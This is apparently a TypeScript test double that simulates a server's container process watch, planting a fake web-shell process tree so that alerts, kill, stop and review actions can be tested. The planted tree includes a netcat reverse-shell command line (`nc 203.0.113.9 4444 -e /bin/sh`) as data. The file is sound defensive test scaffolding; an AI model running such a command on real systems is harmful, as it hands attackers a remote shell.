import { checkReviewNote, MAX_REVIEW } from '../processWatchValidation';
import type {
  ContainerProcessesQuery,
  KillProcessRequest,
  ProcessActionResult,
  ProcessEvidenceInfo,
  ProcessEvidenceQuery,
  ProcessEvidenceReport,
  ProcessNodeInfo,
  ProcessReasonInfo,
  ProcessTreeInfo,
  ReviewProcessEvidenceRequest,
  StopProcessContainerRequest,
} from '../protocol/generated/Runova.ServerCore.Contracts';
import type { FakeContainer } from './fakeDocker';

/**
 * The process watch on the pretend server (T038). Every running container has a quiet tree (the
 * shim, its main process and a worker). A test plants a web shell with `plantWebShell`: php-fpm
 * starts `sh -c "nc ... -e /bin/sh"`, the evidence waits with a Critical alert, and Kill, Stop and
 * Mark reviewed behave as the core's do, refusals included.
 */

export interface FakeProcessWatchDeps {
  now: () => number;
  userName: () => string;
  /** By id, id prefix or name. */
  container: (idOrName: string) => FakeContainer | undefined;
  stop: (containerId: string) => void;
  raise: (resource: string, message: string) => void;
  resolve: (resource: string) => void;
}

const CORE_PID = 700;

function node(
  pid: number,
  parentPid: number,
  name: string,
  argv: string[],
  options: Partial<ProcessNodeInfo> = {},
): ProcessNodeInfo {
  return {
    pid,
    parentPid,
    startTicks: pid * 10,
    name,
    argv,
    argvTruncated: false,
    exe: `/usr/bin/${name}`,
    exeDeleted: false,
    uid: 0,
    user: 'root',
    cpuPercent: 0.1,
    startedAtUnixMs: 0,
    main: false,
    reasons: [],
    connections: [],
    ...options,
  };
}

export class FakeProcessWatch {
  readonly evidence: ProcessEvidenceInfo[] = [];
  /** Planted processes per container id, on top of the quiet tree. */
  readonly planted = new Map<string, ProcessNodeInfo[]>();
  /** Processes killed, as (pid, startTicks). */
  readonly killed: Array<{ pid: number; startTicks: number }> = [];
  readonly reviews: ReviewProcessEvidenceRequest[] = [];
  /** What the core says when it cannot watch, as on a core in its own PID namespace. */
  problem: string | undefined;
  lastCheckAtUnixMs: number | undefined;
  private nextId = 1;

  constructor(private readonly deps: FakeProcessWatchDeps) {}

  /** php-fpm in the container starts a shell that runs nc to an outside address. */
  plantWebShell(containerName = 'shop-web-1'): ProcessEvidenceInfo {
    const container = this.deps.container(containerName);
    if (!container || container.summary.state !== 'running') {
      throw new Error(`The fake core has no running container ${containerName}.`);
    }
    const id = container.summary.id;
    const base = this.base(id);
    const reason: ProcessReasonInfo = { rule: 'webRuntimeShell', text: 'php-fpm started a shell' };
    const tool: ProcessReasonInfo = { rule: 'webRuntimeShell', text: 'php-fpm started nc' };
    const started = this.deps.now() - 60_000;
    const nodes = [
      node(base + 50, base, 'php-fpm', ['php-fpm: master process (/usr/local/etc/php-fpm.conf)'], {
        exe: '/usr/local/sbin/php-fpm',
        startedAtUnixMs: started,
      }),
      node(base + 51, base + 50, 'php-fpm', ['php-fpm: pool www'], {
        exe: '/usr/local/sbin/php-fpm',
        uid: 33,
        user: 'www-data',
        startedAtUnixMs: started,
      }),
      node(base + 52, base + 51, 'sh', ['sh', '-c', 'nc 203.0.113.9 4444 -e /bin/sh'], {
        uid: 33,
        user: 'www-data',
        startedAtUnixMs: started,
        reasons: [reason],
      }),
      node(base + 53, base + 52, 'nc', ['nc', '203.0.113.9', '4444', '-e', '/bin/sh'], {
        uid: 33,
        user: 'www-data',
        startedAtUnixMs: started,
        reasons: [tool],
        connections: [{ local: '172.18.0.3:41000', remote: '203.0.113.9:4444', established: true }],
      }),
    ];
    this.planted.set(id, [...(this.planted.get(id) ?? []), ...nodes]);
    const shell = nodes[2] as ProcessNodeInfo;
    const tree = this.treeOf(container);
    const row: ProcessEvidenceInfo = {
      id: this.nextId++,
      resource: `process:${container.summary.name}`,
      containerId: id,
      containerName: container.summary.name,
      ...(container.summary.composeProject ? { stack: container.summary.composeProject } : {}),
      pid: shell.pid,
      startTicks: shell.startTicks,
      processName: 'sh',
      reasons: [reason, tool],
      firstSeenAtUnixMs: this.deps.now(),
      lastSeenAtUnixMs: this.deps.now(),
      occurrences: 1,
      status: 'open',
      stillRunning: true,
      snapshot: tree,
    };
    this.evidence.unshift(row);
    this.lastCheckAtUnixMs = this.deps.now();
    this.deps.raise(row.resource, `In ${container.summary.name}:\n${reason.text} (sh)`);
    return structuredClone(row);
  }

  report(query: ProcessEvidenceQuery | null | undefined): ProcessEvidenceReport {
    const all = query?.includeReviewed === true;
    const one = query?.id;
    const items = this.evidence
      .filter((row) => (one !== undefined ? row.id === one : all || row.status === 'open'))
      .slice(0, query?.limit ?? 100)
      .map((row) => {
        const { snapshot, ...rest } = row;
        return {
          ...rest,
          stillRunning: this.running(row.containerId, row.pid, row.startTicks),
          ...(one !== undefined && snapshot ? { snapshot } : {}),
        };
      });
    return {
      items,
      openCount: this.evidence.filter((row) => row.status === 'open').length,
      ...(this.problem ? { problem: this.problem } : {}),
      ...(this.lastCheckAtUnixMs ? { lastCheckAtUnixMs: this.lastCheckAtUnixMs } : {}),
    };
  }

  tree(query: ContainerProcessesQuery | null | undefined): ProcessTreeInfo {
    if (!query?.container) {
      return {
        nodes: [
          node(1, 0, 'systemd', ['/sbin/init'], { exe: '/usr/lib/systemd/systemd' }),
          node(CORE_PID, 1, 'runova-core', ['/opt/runova/core/runova-core']),
        ],
        readAtUnixMs: this.deps.now(),
        truncated: false,
        ...(this.problem ? { problem: this.problem } : {}),
      };
    }
    const container = this.deps.container(query.container);
    if (!container || container.summary.state !== 'running') {
      throw new Error('That container is not running.');
    }
    return this.treeOf(container);
  }

  kill(request: KillProcessRequest): ProcessActionResult {
    const refused = (problem: string): ProcessActionResult => ({ problems: [problem] });
    if (request.pid === 1)
      return refused('PID 1 is the system itself. It cannot be killed from here.');
    if (request.pid === CORE_PID) return refused('That is the Runova core itself.');
    const container = request.container ? this.deps.container(request.container) : undefined;
    if (request.container && !container) return refused('The process has already ended.');
    const nodes = container ? this.treeOf(container).nodes : [];
    const target = nodes.find(
      (one) => one.pid === request.pid && one.startTicks === request.startTicks,
    );
    if (!target) return refused('The process has already ended.');
    if (target.main)
      return refused("That is the container's main process. Stop the container instead.");
    const id = container?.summary.id ?? '';
    this.planted.set(
      id,
      (this.planted.get(id) ?? []).filter((one) => one.pid !== target.pid),
    );
    this.killed.push({ pid: request.pid, startTicks: request.startTicks });
    return {
      problems: [],
      done: `Killed ${target.name} (PID ${target.pid}) in ${container?.summary.name ?? 'the host'}.`,
    };
  }

  stop(request: StopProcessContainerRequest): ProcessActionResult {
    const container = this.deps.container(request.container);
    if (!container || container.summary.state !== 'running') {
      return { problems: ['That container is not running.'] };
    }
    this.deps.stop(container.summary.id);
    this.planted.delete(container.summary.id);
    return {
      problems: [],
      done: `Stopped ${container.summary.name}. The site it serves is down until you start it again.`,
    };
  }

  review(request: ReviewProcessEvidenceRequest): ProcessEvidenceReport {
    const ids = [...new Set(request.ids)];
    if (ids.length === 0 || ids.length > MAX_REVIEW) {
      throw new Error(`Pick between 1 and ${MAX_REVIEW} pieces of evidence.`);
    }
    const note = checkReviewNote(request.note ?? undefined);
    if (!note.ok) throw new Error(note.reason);
    this.reviews.push(structuredClone(request));
    const touched = new Set<string>();
    for (const row of this.evidence) {
      if (!ids.includes(row.id) || row.status !== 'open') continue;
      row.status = 'reviewed';
      row.reviewedBy = this.deps.userName();
      row.reviewedAtUnixMs = this.deps.now();
      if (note.value) row.note = note.value;
      touched.add(row.resource);
    }
    for (const resource of touched) {
      if (!this.evidence.some((row) => row.resource === resource && row.status === 'open')) {
        this.deps.resolve(resource);
      }
    }
    return this.report({ includeReviewed: false });
  }

  private base(containerId: string): number {
    return 10_000 + (Number.parseInt(containerId.slice(0, 4), 16) % 50) * 1000;
  }

  private treeOf(container: FakeContainer): ProcessTreeInfo {
    const id = container.summary.id;
    const base = this.base(id);
    const command = container.details.command?.length
      ? container.details.command
      : [container.summary.name];
    const mainName = (command[0] ?? 'sh').split('/').pop() ?? 'sh';
    const at = this.deps.now() - 3_600_000;
    const nodes = [
      node(
        base,
        1,
        'containerd-shim',
        ['/usr/bin/containerd-shim-runc-v2', '-id', id.slice(0, 12)],
        {
          startedAtUnixMs: at,
        },
      ),
      node(base + 1, base, mainName, command, { main: true, startedAtUnixMs: at, cpuPercent: 0.4 }),
      node(base + 2, base + 1, mainName, [`${mainName}: worker process`], {
        uid: 101,
        user: 'nginx',
        startedAtUnixMs: at,
      }),
      ...(this.planted.get(id) ?? []),
    ];
    return {
      containerId: id,
      containerName: container.summary.name,
      nodes: structuredClone(nodes),
      readAtUnixMs: this.deps.now(),
      truncated: false,
      ...(this.problem ? { problem: this.problem } : {}),
    };
  }

  private running(containerId: string | undefined, pid: number, startTicks: number): boolean {
    if (!containerId) return false;
    const container = this.deps.container(containerId);
    if (!container || container.summary.state !== 'running') return false;
    return this.treeOf(container).nodes.some(
      (one) => one.pid === pid && one.startTicks === startTicks,
    );
  }
}
